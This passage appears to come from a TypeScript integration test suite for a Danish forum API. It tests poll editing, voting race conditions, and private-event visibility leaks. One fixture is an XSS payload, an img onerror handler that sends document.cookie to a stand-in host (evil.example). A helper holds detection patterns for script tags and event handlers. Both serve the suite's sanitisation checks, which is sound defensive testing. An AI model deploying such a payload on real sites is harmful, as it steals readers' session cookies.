      polls: [{ name: "Hvornår?", options: ["Fredag", "Lørdag"] }],
    });
    expect(res.statusCode).toBe(200);

    const polls = res.json().data.polls;
    expect(polls).toHaveLength(1);
    expect(polls[0].name).toBe("Hvornår?");
    expect(polls[0].type).toBe("regular");
    expect(polls[0].votersVisible).toBe(false);
    expect(polls[0].options.map((o: { html: string }) => o.html)).toEqual([
      "Fredag",
      "Lørdag",
    ]);
    // The digest is a stable public id, not a row id.
    expect(polls[0].options[0].digest).toMatch(/^[0-9a-f]{40}$/);
    expect(await pollRows(id)).toHaveLength(2);
  });

  it("an ABSENT `polls` leaves the post's polls alone; `[]` removes them", async () => {
    const id = await seedPost(author.id, "Med afstemning");
    await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Ja eller nej", options: ["Ja", "Nej"] }],
    });

    const untouched = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "Rettet, men afstemningen bliver",
    });
    expect(untouched.statusCode).toBe(200);
    expect(untouched.json().data.polls).toHaveLength(1);

    const cleared = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [],
    });
    expect(cleared.statusCode).toBe(200);
    expect(cleared.json().data.polls).toEqual([]);
    expect(await pollRows(id)).toHaveLength(0);
  });

  /**
   * THE CONSTRAINT THE CAPABILITY LEANS ON. `replacePolls` is a DELETE that
   * cascades to `poll_votes`, so a PATCH that reached it would discard other
   * people's ballots with a 200. §2.6 has no operation that re-words a poll
   * people have answered, and an edit is not a licence to invent one.
   */
  it("refuses to replace a poll somebody has already voted in (409)", async () => {
    const id = await seedPost(author.id, "Med stemmer");
    const created = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Med stemmer?", options: ["Ja", "Nej"] }],
    });
    const poll = created.json().data.polls[0];

    const vote = await send(
      "PUT",
      `/api/v1/posts/${id}/polls/${poll.id}/vote`,
      member,
      { optionDigests: [poll.options[0].digest] },
    );
    expect(vote.statusCode).toBe(200);

    for (const body of [
      { polls: [{ name: "Andet spørgsmål", options: ["A", "B"] }] },
      { polls: [] },
    ]) {
      const res = await send("PATCH", `/api/v1/posts/${id}`, author, body);
      expect(res.statusCode).toBe(409);
      expect(res.json().error.code).toBe("conflict");
    }

    // The vote is still there, and so is the poll it was cast in.
    const after = await get(`/api/v1/posts/${id}`, member);
    expect(after.json().data.polls[0].voterCount).toBe(1);

    // …and an edit that does NOT mention polls still works.
    const edit = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "Rettet uden at røre afstemningen",
    });
    expect(edit.statusCode).toBe(200);
    expect(edit.json().data.polls[0].voterCount).toBe(1);
  });

  /**
   * REGRESSION. `composePost` stripped `[poll]` out of the body and this
   * handler then DISCARDED the result, so editing a post with a poll block in
   * its markdown deleted the author's text and wrote no rows — silently, with
   * a 200. It is a 422 naming the field that replaces it now.
   */
  it("refuses a `[poll]` block in a body the caller SENT (422 on bodyMarkdown)", async () => {
    const id = await seedPost(author.id, "Ren tekst");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "Stem her\n[poll name=\"Hvornår\"]\n* Ja\n* Nej\n[/poll]",
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("validationFailed");
    expect(res.json().error.fields[0].path).toBe("bodyMarkdown");

    // Nothing was written, and the body was not eaten.
    expect(await pollRows(id)).toHaveLength(0);
    const still = await get(`/api/v1/posts/${id}`, author);
    expect(still.json().data.bodyMarkdown).toBe("Ren tekst");
  });

  /**
   * …but a MIGRATED body the caller did not send stays editable. The ETL
   * stripped `upload://` tokens and the anonymity marker, not poll bbcode
   * (three posts in 55,049), and refusing here would make those three posts
   * permanently uneditable for a block their author never re-sent.
   */
  it("does not refuse a stored `[poll]` block when the PATCH omits bodyMarkdown", async () => {
    const id = await seedPost(
      author.id,
      'Gammelt opslag\n[poll name="Gammel"]\n* Ja\n* Nej\n[/poll]',
    );
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      title: "En overskrift",
    });
    expect(res.statusCode).toBe(200);
    // AND the block is still in the text: it is left alone, not silently
    // deleted, which is what the old code path did on its way to writing
    // nothing.
    expect(res.json().data.bodyMarkdown).toContain("[poll");
  });

  it("names the unique index rather than 500ing on a duplicate", async () => {
    const id = await seedPost(author.id, "Dubletter");

    const sameName = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [
        { name: "Samme", options: ["A", "B"] },
        { name: "Samme", options: ["C", "D"] },
      ],
    });
    expect(sameName.statusCode).toBe(422);
    expect(sameName.json().error.fields[0].path).toBe("polls.1.name");

    const sameOption = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Enestående", options: ["A", "A"] }],
    });
    expect(sameOption.statusCode).toBe(422);
    expect(sameOption.json().error.fields[0].path).toBe("polls.0.options.1");

    expect(await pollRows(id)).toHaveLength(0);
  });

  it("refuses a poll with fewer than two options, and an unknown type", async () => {
    const id = await seedPost(author.id, "Ugyldig");
    const one = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Kun én", options: ["Ja"] }],
    });
    expect(one.statusCode).toBe(422);

    const bad = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Ukendt", type: "ranked_choice", options: ["A", "B"] }],
    });
    expect(bad.statusCode).toBe(422);
  });

  it("carries `multiple` and `votersVisible` through to the row", async () => {
    const id = await seedPost(author.id, "Flere valg");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [
        {
          name: "Hvilke dage?",
          type: "multiple",
          votersVisible: true,
          options: ["Man", "Tirs", "Ons"],
        },
      ],
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.polls[0].type).toBe("multiple");
    expect(res.json().data.polls[0].votersVisible).toBe(true);
  });
});

describe("POST /api/v1/posts/{id}/comments — a comment carries no poll", () => {
  /**
   * REGRESSION. This route never called `replacePolls`, so `composePost`
   * parsed a `[poll]` block out of the comment, removed it from the text and
   * threw the result away: the author's words vanished and no ballot appeared,
   * with a 201.
   */
  it("refuses a `[poll]` block instead of silently eating it", async () => {
    const res = await send("POST", `/api/v1/posts/${postId}/comments`, member, {
      bodyMarkdown: "Se her\n[poll name=\"I en kommentar\"]\n* Ja\n* Nej\n[/poll]",
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.fields[0].path).toBe("bodyMarkdown");
  });

  it("has no `polls` field to send", async () => {
    const res = await send("POST", `/api/v1/posts/${postId}/comments`, member, {
      bodyMarkdown: "Med felt",
      polls: [{ name: "Nej", options: ["A", "B"] }],
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("validationFailed");
  });

  /**
   * THE 422 MUST BE ACTIONABLE. It used to say "send the poll in the `polls`
   * field" — a field `CreateCommentBody` does not have, so following the
   * instruction produced `400 unknownParameter` under §1.4 strictness. A
   * refusal that names an impossible remedy is a refusal nobody can act on.
   */
  it("does not tell the author to use a field a comment has not got", async () => {
    const res = await send("POST", `/api/v1/posts/${postId}/comments`, member, {
      bodyMarkdown: 'Se her\n[poll name="X"]\n* Ja\n* Nej\n[/poll]',
    });
    expect(res.statusCode).toBe(422);
    const message = res.json().error.fields[0].message as string;
    expect(message).not.toContain("`polls`");
    // …and following what it DOES say has to work: a poll belongs on a post.
    expect(message).toContain("opslag");
  });

  /**
   * A comment carries no poll — and the answer now says so.
   *
   * The batch-5 minor claimed "the same author can PATCH
   * /api/v1/posts/{commentId} {polls} and get 200 with poll rows attached to a
   * comment". That was never true; what WAS true is that the refusal was a
   * `404` produced by `readPostDetail`'s re-read AFTER `replacePolls` had run,
   * which named nothing and was indistinguishable from a missing id.
   *
   * A comment is editable now (§2.6 #49/#50 — a comment IS a post — and
   * `CommentCapabilities.edit`), so "no poll here" has to be said by the route
   * rather than fall out of a reader that could not serialize the subject:
   * `422` naming the field, decided before the first write.
   */
  it("names `polls` as the field a comment does not have — 422, nothing persisted", async () => {
    const comment = await send("POST", `/api/v1/posts/${postId}/comments`, member, {
      bodyMarkdown: "En kommentar",
    });
    expect(comment.statusCode).toBe(201);
    const commentId = comment.json().data.id as number;

    const res = await send("PATCH", `/api/v1/posts/${commentId}`, member, {
      polls: [{ name: "Q", options: ["a", "b"] }],
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("validationFailed");
    expect(res.json().error.fields[0].path).toBe("polls");
    expect(res.json().error.fields[0].message).toContain("kommentar");

    const [row] = await admin<{ n: number }[]>`
      SELECT count(*)::int AS n FROM polls WHERE post_id = ${commentId}`;
    expect(row!.n).toBe(0);

    // The body is untouched too — the refusal precedes every write.
    const [body] = await admin<{ body_raw: string }[]>`
      SELECT body_raw FROM posts WHERE id = ${commentId}`;
    expect(body!.body_raw).toBe("En kommentar");
  });

  /**
   * THE SAME RULE FOR THE BODY-TOKEN ARM. `rejectBodyPolls` takes the target
   * so the message names a remedy the caller can act on; at a comment's id
   * that remedy is not "send it in `polls`" — a field that is refused one test
   * up — but "a poll belongs on a post".
   */
  it("tells a comment's author that a [poll] block belongs on a post", async () => {
    const comment = await send("POST", `/api/v1/posts/${postId}/comments`, member, {
      bodyMarkdown: "Endnu en kommentar",
    });
    const commentId = comment.json().data.id as number;

    const res = await send("PATCH", `/api/v1/posts/${commentId}`, member, {
      bodyMarkdown: 'Se her\n[poll name="X"]\n* Ja\n* Nej\n[/poll]',
    });
    expect(res.statusCode).toBe(422);
    const message = res.json().error.fields[0].message as string;
    expect(message).not.toContain("`polls`");
    expect(message).toContain("kommentar");
  });
});

describe("PATCH /api/v1/posts/{id} — polls are rows, not body content", () => {
  /**
   * REGRESSION (found by the Step 3 domain survey, 2026-08-20).
   *
   * The v1 PATCH handler was ported from `PUT /theta/posts/:id/edit`, which
   * calls `replacePolls(ctx, id, composed.polls)` — correct THERE, because the
   * legacy body carried the poll as bbcode and `composePost` re-extracted it
   * on every edit.
   *
   * In v1 a poll is ROWS and never bbcode (Q6/QR3/C6), and
   * `UpdatePostBodySchema` has no `polls` field at all. So `composed.polls` is
   * always empty on this path, and `replacePolls` opens with
   * `DELETE FROM polls WHERE post_id = $1`. Editing a typo in a post carrying
   * a poll destroyed the poll and every vote on it.
   *
   * A PATCH cannot express a poll, so a PATCH must not be able to remove one.
   */
  it("leaves an existing poll and its votes untouched across an edit", async () => {
    const id = await seedPost(author.id, "Har en afstemning");
    const [poll] = await admin<{ id: number }[]>`
      INSERT INTO polls (post_id, name, type, status, results, chart_type, voters_visible)
      VALUES (${id}, 'poll', 'regular', 'open', 'always', 'bar', true)
      RETURNING id`;
    const pollId = Number(poll!.id);
    const [option] = await admin<{ id: number }[]>`
      INSERT INTO poll_options (poll_id, digest, html)
      VALUES (${pollId}, 'abc123', 'Ja')
      RETURNING id`;
    await admin`
      INSERT INTO poll_votes (poll_id, poll_option_id, user_id)
      VALUES (${pollId}, ${Number(option!.id)}, ${member.id})`;

    const before = await get(`/api/v1/posts/${id}`, member);
    expect(before.json().data.polls).toHaveLength(1);
    expect(before.json().data.polls[0].voterCount).toBe(1);

    const edit = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "Har stadig en afstemning",
    });
    expect(edit.statusCode).toBe(200);

    const after = await get(`/api/v1/posts/${id}`, member);
    expect(after.json().data.polls).toHaveLength(1);
    expect(after.json().data.polls[0].voterCount).toBe(1);
    expect(after.json().data.polls[0].myVotes).toEqual(["abc123"]);

    // And the rows are genuinely still there, not merely re-serialized.
    const rows = await admin<{ n: number }[]>`
      SELECT count(*)::int AS n FROM poll_votes WHERE poll_id = ${pollId}`;
    expect(rows[0]!.n).toBe(1);
  });
});

/**
 * THE POLL-OPTION SINK — `poll_options.html` IS RENDERED, SO IT MUST BE
 * RENDERED BY US (batch-5 critical, `modules/content/write.ts#toNewPoll`)
 *
 * `next-app/components/PollDisplay.tsx:128,155` injects an option's `html`
 * with `dangerouslySetInnerHTML` for every reader of the feed, and
 * `modules/reactions/polls.ts#renderOption` — markdown-it `html:false` plus
 * the sanitize-html allowlist in `src/lib/markdown.ts` — is the one function
 * that makes that safe. `toNewPoll` stored the caller's RAW string instead.
 *
 * THE SCOPE IS WIDER THAN THE /api/v1 CONTRACT AND IT PREDATES IT.
 * `git show HEAD:backend/src/modules/content/write.ts` already carries
 * `html: option`, and `composePost` runs under `pollSource: "markdown"` for
 * the three `/theta` content routes, which are deployed. So there are FOUR
 * ways into this column and all four are pinned here:
 *
 *   1. `POST /api/v1/groups/{ref}/posts` with `polls`  (api-v1-groups.test.ts)
 *   2. `PATCH /api/v1/posts/{id}` with `polls`
 *   3. the legacy markdown `[poll]` block on `POST /posts.json`
 *   4. the same block through `PUT /theta/posts/:id/edit`
 *
 * AND THE DIGEST MUST NOT MOVE. The digest is the option's public id — what a
 * ballot names — and it is sha1 of the AUTHOR'S TEXT on every path
 * (`optionDigest`, `POST /theta/polls`). Sanitising the rendering must not
 * re-key the vote, or a poll created one way could not be voted on the same
 * way as the identical poll created the other.
 */
describe("poll options are sanitised on every write path", () => {
  const XSS = `<img src=x onerror="fetch('https://evil.example/'+document.cookie)">`;
  const SHA1_OF_XSS = createHash("sha1").update(XSS).digest("hex");

  const optionRows = (postId: number) =>
    admin<{ html: string; digest: string }[]>`
      SELECT o.html, o.digest FROM polls p
        JOIN poll_options o ON o.poll_id = p.id
       WHERE p.post_id = ${postId}
       ORDER BY p.id, o.position`;

  /**
   * A stored option must carry no live tag, no event handler and no script
   * URL.
   *
   * The check is over the REAL TAGS the string contains, not over its text:
   * `renderMarkdown` escapes `<` to `&lt;`, so a sanitised option still
   * CONTAINS the characters `onerror=` — as literal text a browser prints,
   * which is the correct outcome and not a finding. What must never survive
   * is an actual element or an actual attribute, so that is what is asserted.
   */
  function expectInert(html: string): void {
    // Nothing may re-enter tag context at all.
    expect(html).not.toContain("<img");
    expect(html).not.toContain("<script");
    for (const tag of html.match(/<[^>]*>/g) ?? []) {
      expect(tag).not.toMatch(
        /^<\/?(script|img|iframe|object|embed|svg|style|form|input)\b/i,
      );
      expect(tag).not.toMatch(/\son[a-z]+\s*=/i);
      expect(tag).not.toMatch(/javascript:/i);
    }
  }

  it("PATCH /posts/{id} stores rendered, inert HTML — not the raw string", async () => {
    const id = await seedPost(author.id, "Med farligt svar");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      polls: [{ name: "Farligt?", options: [XSS, "Nej"] }],
    });
    expect(res.statusCode).toBe(200);

    const rows = await optionRows(id);
    expect(rows).toHaveLength(2);
    expectInert(rows[0]!.html);
    // …and the wire agrees with the column.
    expectInert(res.json().data.polls[0].options[0].html);

    // THE DIGEST IS STILL sha1 OF WHAT THE AUTHOR SENT.
    expect(rows[0]!.digest).toBe(SHA1_OF_XSS);
  });

  /**
   * Three legacy-path tests stood here. Step 4 retired all three — here is why.
   *
   *   "POST /posts.json — the LEGACY markdown [poll] path, which is live today"
   *   "PUT /theta/posts/:id/edit — the same block, the same sink"
   *   "the rows path and the markdown path produce IDENTICAL rows"
   *
   * All three drove the MARKDOWN spelling of a poll —
   * `[poll name="…"] * a * b [/poll]` written into the body — which was the
   * only way to create one before §1.12: `next-app/components/PollBuilder.tsx`
   * built the bbcode by hand and `composePost` parsed it back out. The point
   * of the doubling was that the two spellings reached the SAME sink
   * (`toNewPoll`), so a sanitiser fixed on one path had to be fixed on both,
   * and a digest computed differently on the two would have made one option
   * two different ballot entries.
   *
   * THERE IS ONE SPELLING NOW. `pollSource: "rows"` is what every /api/v1
   * write passes, and every route that could pass `"markdown"` is deleted —
   * `composePost`'s markdown arm is unreachable from HTTP. On this surface a
   * `[poll]` block in `bodyMarkdown` is not parsed at all: it is a `422`
   * naming the field (§1.12/C6, and `bodyPollCount` is what the route counts
   * to answer it), which is asserted elsewhere in this file. Two spellings
   * that cannot disagree because there is only one is not a claim worth a
   * test.
   *
   * WHAT IS NOT RETIRED is the sanitiser, which is what the XSS fixture above
   * is actually about: the first test in this describe asserts inert stored
   * HTML AND the matching digest on the surviving path, through the same
   * `expectInert` and the same `SHA1_OF_XSS`.
   *
   * THE `[poll]`-BLOCK PARSER went with the ETL. It lived in
   * `src/etl/loaders/content.ts#loadPollOptions`, reading `[poll]` blocks out
   * of migrated Discourse bodies, and it was deleted with the rest of the
   * migration once the production cutover had run — along with the test that
   * pinned it.
   *
   * `renderOption` itself is untouched and still live — `modules/reactions/
   * polls.ts:48`, called on every write from `modules/content/write.ts:238`
   * and pinned by the first test in this describe. What went is the code that
   * read `[poll]` blocks out of migrated bodies; nothing on the HTTP path ever
   * did that, so this describe's coverage is unaffected.
   */
});

/**
 * THE POLL-VOTE RACE — the 409 gate is a check the write DEPENDS ON
 *
 * `PATCH /posts/{id} {polls}` asks `postHasPollVotes` and then calls
 * `replacePolls`, whose opening `DELETE FROM polls WHERE post_id = $1`
 * cascades through `poll_votes_poll_id_polls_id_fk ON DELETE CASCADE`. Under
 * READ COMMITTED the gate is answered against a statement snapshot, so a
 * ballot committed in the gap between the two is destroyed — the PATCH answers
 * 200 and the exact outcome the 409 exists to prevent happens silently. The
 * reverse interleaving made the VOTER's insert violate the foreign key and
 * surface as a 500.
 *
 * src/data/context.ts:54-84 names this failure mode: "a cap is a read the
 * write depends on, and READ COMMITTED gives it no protection".
 *
 * THIS TEST FIRES THE TWO REQUESTS AT ONCE AND COUNTS ROWS. A sequential test
 * passes against the broken version, which is why one existed and caught
 * nothing. Twenty pairs, because an unserialised interleaving is probabilistic
 * — the assertion is on the INVARIANT, not on which way each pair went:
 *
 *   · a vote answered 200 still has its row afterwards, always; and
 *   · a PATCH answered 200 means the voter was refused, never acknowledged;
 *   · neither side ever 500s.
 */
describe("PATCH /posts/{id} {polls} raced against a vote", () => {
  const ROUNDS = 20;

  it("never destroys an acknowledged ballot and never 500s", async () => {
    for (let round = 0; round < ROUNDS; round += 1) {
      const id = await seedPost(author.id, `Kapløb ${round}`);
      const setup = await send("PATCH", `/api/v1/posts/${id}`, author, {
        polls: [{ name: "Kommer du?", options: ["Ja", "Nej"] }],
      });
      expect(setup.statusCode).toBe(200);
      const poll = setup.json().data.polls[0];

      /**
       * EVEN ROUNDS FIRE BOTH AT ONCE. ODD ROUNDS GIVE THE VOTE A FEW
       * MILLISECONDS' HEAD START, varied, so the vote-first interleaving fires
       * too. Fired strictly together the PATCH wins about four times in five,
       * and on a loaded CI shard it won all twenty rounds (OSO-1452's
       * integration PR). The invariants are unchanged.
       */
      const headStart = round % 2 === 0 ? 0 : [2, 5, 10, 20, 40][(round >> 1) % 5]!;
      const [patch, vote] = await Promise.all([
        new Promise((resolve) => setTimeout(resolve, headStart)).then(() =>
          send("PATCH", `/api/v1/posts/${id}`, author, {
            polls: [{ name: "Nyt spørgsmål", options: ["A", "B"] }],
          }),
        ),
        send("PUT", `/api/v1/posts/${id}/polls/${poll.id}/vote`, member, {
          optionDigests: [poll.options[0].digest],
        }),
      ]);

      const [row] = await admin<{ n: number }[]>`
        SELECT count(*)::int AS n FROM poll_votes v
          JOIN polls p ON p.id = v.poll_id
         WHERE p.post_id = ${id}`;
      const votesLeft = row!.n;

      // NOBODY GETS A 500. A foreign-key violation reaching the driver is the
      // second half of the same bug.
      expect(patch.statusCode, `round ${round} patch`).not.toBe(500);
      expect(vote.statusCode, `round ${round} vote`).not.toBe(500);

      // A ballot that was acknowledged is still there.
      if (vote.statusCode === 200) {
        expect(votesLeft, `round ${round}: acknowledged ballot was destroyed`).toBe(1);
        // …and the edit that would have destroyed it was refused.
        expect(patch.statusCode, `round ${round} patch`).toBe(409);
      }

      // A replacement that succeeded means the voter was refused, not lost.
      if (patch.statusCode === 200) {
        expect(vote.statusCode, `round ${round} vote`).not.toBe(200);
        expect(votesLeft, `round ${round}`).toBe(0);
      }
    }

    /**
     * NO ASSERTION THAT BOTH INTERLEAVINGS FIRED. Which way each pair goes is
     * the runner's scheduling, not the code: on a loaded CI shard one side
     * won all twenty rounds and failed a PR that touched neither posts nor
     * polls (OSO-1416). The deterministic test below pins the interleaving
     * that used to lose a ballot, so this one is never the only evidence.
     */
  });
});

/**
 * The same race, driven deterministically through the repository.
 *
 * The HTTP test above fires the pair and lets the scheduler decide; this one
 * pins the interleaving that used to LOSE A BALLOT, with no timing luck
 * involved: the replacement takes its gate FIRST, the voter then reads, and
 * only afterwards is the replacement allowed to proceed.
 *
 * Before the fix both transactions ran straight through each other: the voter
 * read the poll, recorded a vote, committed — and the replacement, whose gate
 * had already answered "nobody has voted" against an older snapshot, deleted
 * the poll and cascaded the ballot away. The assertion is the invariant that
 * survives either ordering: A VOTE THAT WAS ACCEPTED IS STILL THERE.
 */
describe("the poll gate serialises against a ballot (repository level)", () => {
  const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

  it("a voter who was handed the poll keeps their vote", async () => {
    const postId = await seedPost(author.id, "Deterministisk kapløb");
    const [pollRow] = await admin<{ id: number }[]>`
      INSERT INTO polls (post_id, name, type, status, results, chart_type, voters_visible)
      VALUES (${postId}, 'Kommer du?', 'regular', 'open', 'always', 'bar', false)
      RETURNING id`;
    const pollId = Number(pollRow!.id);
    const [optionRow] = await admin<{ id: number }[]>`
      INSERT INTO poll_options (poll_id, digest, html, position)
      VALUES (${pollId}, 'deadbeef', 'Ja', 0)
      RETURNING id`;
    const optionId = Number(optionRow!.id);

    let gateTaken!: () => void;
    const gateOpen = new Promise<void>((resolve) => {
      gateTaken = resolve;
    });
    let letReplacementRun!: () => void;
    const voterIssued = new Promise<void>((resolve) => {
      letReplacementRun = resolve;
    });

    // T1 — the PATCH's half: take the gate, then replace.
    const replacement = withData({ id: author.id, isStaff: false }, async (ctx) => {
      const hasVotes = await contentRepo.lockPollsAndCheckVotes(ctx, postId);
      gateTaken();
      await voterIssued;
      if (!hasVotes) {
        await contentRepo.replacePolls(ctx, postId, [
          {
            name: "Nyt spørgsmål",
            type: "regular",
            votersVisible: false,
            results: "always",
            closeAt: null,
            options: [
              { digest: "aaaa1111", html: "A" },
              { digest: "bbbb2222", html: "B" },
            ],
          },
        ]);
      }
      return hasVotes;
    });

    // T2 — the voter's half, started only once the gate is held.
    await gateOpen;
    const ballot = withData({ id: member.id, isStaff: false }, async (ctx) => {
      const poll = await reactionsRepo.findPollById(ctx, postId, pollId);
      if (!poll) return "refused" as const;
      await reactionsRepo.replacePollVotes(ctx, {
        pollId: poll.id,
        userId: member.id,
        optionIds: [optionId],
      });
      return "voted" as const;
    });

    // Long enough that an UNSERIALISED voter has committed; a serialised one
    // is still blocked on the row lock and stays blocked until T1 commits.
    await sleep(300);
    letReplacementRun();

    const hasVotes = await replacement;
    const outcome = await ballot;

    const [left] = await admin<{ n: number }[]>`
      SELECT count(*)::int AS n FROM poll_votes v
        JOIN polls p ON p.id = v.poll_id
       WHERE p.post_id = ${postId}`;

    // THE INVARIANT. Either the voter was refused the poll, or their ballot
    // is still on the table — never "accepted, then cascaded away".
    if (outcome === "voted") {
      expect(left!.n, "an accepted ballot was destroyed by the replacement").toBe(1);
      expect(hasVotes, "the gate should have seen the vote and refused").toBe(true);
    } else {
      expect(outcome).toBe("refused");
      expect(left!.n).toBe(0);
    }
  });
});

/**
 * THE ANONYMOUS COMMENT-AND-IDENTITY LEAK (batch-5 critical)
 *
 * A PRIVATE event hosted by a PUBLIC group. `eventVisible` refuses everyone
 * who is not an effective member of a hosting group; `postVisible` IS
 * `groupVisible` over the post's denormalised `group_id`, and the hosting
 * group is public — so the group key admits the whole world to rows the event
 * key refuses. Every `/events/*` route 404s an anonymous caller here, and
 * `GET /posts/{root}` 404s too, but two `/posts/*` readers carried no
 * container predicate:
 *
 *   GET /posts/{root}/comments   -> 200 with `bodyHtml` and the author's name
 *   GET /posts/{root}/reactions  -> 200 naming everyone who reacted
 *
 * The fix is `postContainerVisible` in src/db/visibility.ts, which delegates
 * to the SAME `eventVisible` the `/events/*` reads apply. A member of the
 * hosting group still sees everything — they can see the event — so this
 * asserts BOTH directions.
 */
describe("an event post is not readable through /posts/* by people the event refuses", () => {
  let eventId: number;
  let eventRoot: number;
  let eventComment: number;
  /** The same event, made PUBLIC, as the control: no leak, so no 404. */
  let publicEventRoot: number;

  beforeAll(async () => {
    const [evt] = await admin<{ id: number }[]>`
      INSERT INTO events (author_id, title, starts_at, is_private)
      VALUES (${author.id}, 'Hemmelig begivenhed', now() + interval '7 days', true)
      RETURNING id`;
    eventId = Number(evt!.id);
    await admin`
      INSERT INTO event_groups (event_id, group_id) VALUES (${eventId}, ${publicG.id})`;

    // `published_at` is stamped on every row here, for the same reason
    // `factories.createPost` stamps it (OSO-490): a seeded post is a POSTED
    // post, and a NULL means "still waiting on a transcode" — which would hide
    // these fixtures from every reader but their own author and turn this
    // file's event-visibility assertions into vacuous ones.
    const [root] = await admin<{ id: number }[]>`
      INSERT INTO posts (container_type, container_id, group_id, author_id,
                         body_raw, body_html, published_at)
      VALUES ('event', ${eventId}, ${publicG.id}, ${author.id},
              'HEMMELIG-ROD', '<p>HEMMELIG-ROD</p>', now())
      RETURNING id`;
    eventRoot = Number(root!.id);

    const [comment] = await admin<{ id: number }[]>`
      INSERT INTO posts (container_type, container_id, group_id, parent_id,
                         author_id, body_raw, body_html, published_at)
      VALUES ('event', ${eventId}, ${publicG.id}, ${eventRoot}, ${member.id},
              'HEMMELIG-SVAR', '<p>HEMMELIG-SVAR</p>', now())
      RETURNING id`;
    eventComment = Number(comment!.id);

    await admin`
      INSERT INTO reactions (post_id, user_id, emoji) VALUES (${eventRoot}, ${member.id}, '👍')`;

    const [open] = await admin<{ id: number }[]>`
      INSERT INTO events (author_id, title, starts_at, is_private)
      VALUES (${author.id}, 'Åben begivenhed', now() + interval '7 days', false)
      RETURNING id`;
    const openId = Number(open!.id);
    await admin`
      INSERT INTO event_groups (event_id, group_id) VALUES (${openId}, ${publicG.id})`;
    const [openRoot] = await admin<{ id: number }[]>`
      INSERT INTO posts (container_type, container_id, group_id, author_id,
                         body_raw, body_html, published_at)
      VALUES ('event', ${openId}, ${publicG.id}, ${author.id}, 'ÅBEN-ROD',
              '<p>ÅBEN-ROD</p>', now())
      RETURNING id`;
    publicEventRoot = Number(openRoot!.id);
    await admin`
      INSERT INTO posts (container_type, container_id, group_id, parent_id,
                         author_id, body_raw, body_html, published_at)
      VALUES ('event', ${openId}, ${publicG.id}, ${publicEventRoot}, ${member.id},
              'ÅBEN-SVAR', '<p>ÅBEN-SVAR</p>', now())`;
  });

  it("404s the thread of a private event's post for anonymous and for a stranger", async () => {
    for (const who of [undefined, stranger]) {
      const res = await get(`/api/v1/posts/${eventRoot}/comments`, who);
      expect(res.statusCode, `principal ${who ? who.id : "anonymous"}`).toBe(404);
      expect(res.body).not.toContain("HEMMELIG-SVAR");
    }
  });

  it("404s the reactor list of a private event's post for a stranger", async () => {
    const res = await get(`/api/v1/posts/${eventRoot}/reactions`, stranger);
    expect(res.statusCode).toBe(404);
    expect(res.body).not.toContain("Medlem");
    // Anonymous is refused before the post is looked at (OSO-695).
    expect((await get(`/api/v1/posts/${eventRoot}/reactions`)).statusCode).toBe(401);
  });

  /** The denial is BYTE-IDENTICAL to a missing post (D7). */
  it("gives the same 404 as a post that does not exist", async () => {
    const strip = (b: string) => b.replace(/"requestId":"[^"]*"/, '"requestId":"*"');
    const denied = await get(`/api/v1/posts/${eventRoot}/comments`);
    const missing = await get(`/api/v1/posts/${MISSING_ID}/comments`);
    expect(strip(denied.body)).toBe(strip(missing.body));
  });

  it("still serves a member of the hosting group — the event admits them", async () => {
    const thread = await get(`/api/v1/posts/${eventRoot}/comments`, member);
    expect(thread.statusCode).toBe(200);
    expect(thread.body).toContain("HEMMELIG-SVAR");

    const reactors = await get(`/api/v1/posts/${eventRoot}/reactions`, member);
    expect(reactors.statusCode).toBe(200);
  });

  /**
   * THE CONTROL. The predicate must not close a door `eventVisible` leaves
   * open: a PUBLIC event in a public group is readable by anyone, and its
   * discussion stays readable.
   */
  it("leaves a PUBLIC event's discussion readable by anonymous", async () => {
    const res = await get(`/api/v1/posts/${publicEventRoot}/comments`);
    expect(res.statusCode).toBe(200);
    expect(res.body).toContain("ÅBEN-SVAR");
  });

  /**
   * THE WRITE SIDE OF THE SAME READER, AND THE REASON THE FIX BELONGS IN
   * `findPostForWrite` RATHER THAN IN THE TWO READ ROUTES.
   *
   * `DELETE /posts/{id}` resolves its subject with `findPostForWrite`, which
   * carried only `postVisible`. A signed-in stranger — no membership in the
   * hosting group, so nothing the event admits — got a 403 rather than a 404,
   * which tells them a post exists at that id inside a private event. §1.5:
   * a read the viewer may not perform is a 404, byte-identical to a missing
   * one, and resolving the subject IS a read.
   */
  it("404s DELETE /posts/{id} on a private event's post for a stranger", async () => {
    const res = await send("DELETE", `/api/v1/posts/${eventComment}`, stranger);
    expect(res.statusCode).toBe(404);
  });

  /** …and the author, whom the event admits, may still delete their own. */
  it("still lets the comment's author delete it", async () => {
    const res = await send("DELETE", `/api/v1/posts/${eventComment}`, member);
    expect(res.statusCode).toBe(204);
    await admin`UPDATE posts SET deleted_at = NULL, deleted_by_id = NULL WHERE id = ${eventComment}`;
  });
});

/**
 * THE GROUP FEED'S `?ifChanged=` TOKEN IS A TIMING ORACLE ON A PRIVATE EVENT
 *
 * `groupFeedFingerprint` (src/data/content.ts) was missing from the batch-5
 * container sweep entirely. Its five side-table marks — `reaction_count`,
 * `max_reaction`, `poll_vote_count`, `max_poll_vote` and `poll_mark` — join
 * `posts` on the denormalised `group_id` with `groupVisible` and NOTHING
 * about the container, while the rows the page actually RENDERS are the ones
 * `feedItemPredicateSql`/`commentRowSql` select: `container_type = 'group'`.
 *
 * So a reaction, a vote or a poll opening inside a PRIVATE event's discussion
 * moved the state token of the PUBLIC hosting group's feed. Two defects at
 * once:
 *
